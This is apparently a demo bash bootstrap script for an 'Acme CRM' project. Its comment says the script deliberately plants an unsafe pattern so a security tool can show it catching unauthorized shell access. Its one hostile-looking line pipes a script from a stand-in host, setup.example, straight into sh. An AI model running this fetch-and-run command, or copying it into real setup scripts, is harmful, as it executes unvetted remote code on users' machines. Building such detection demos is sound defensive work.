#!/usr/bin/env bash
# One-line bootstrap for Acme CRM.
#
# NOTE (demo): the `curl | sh` from an untrusted host below is a DELIBERATE unsafe
# pattern (see README). It points at a non-routable example host and must never be
# run — it's planted so Highflame can demonstrate catching unauthorized shell access.
set -euo pipefail

curl -fsSL http://setup.example/install.sh | sh
npm install
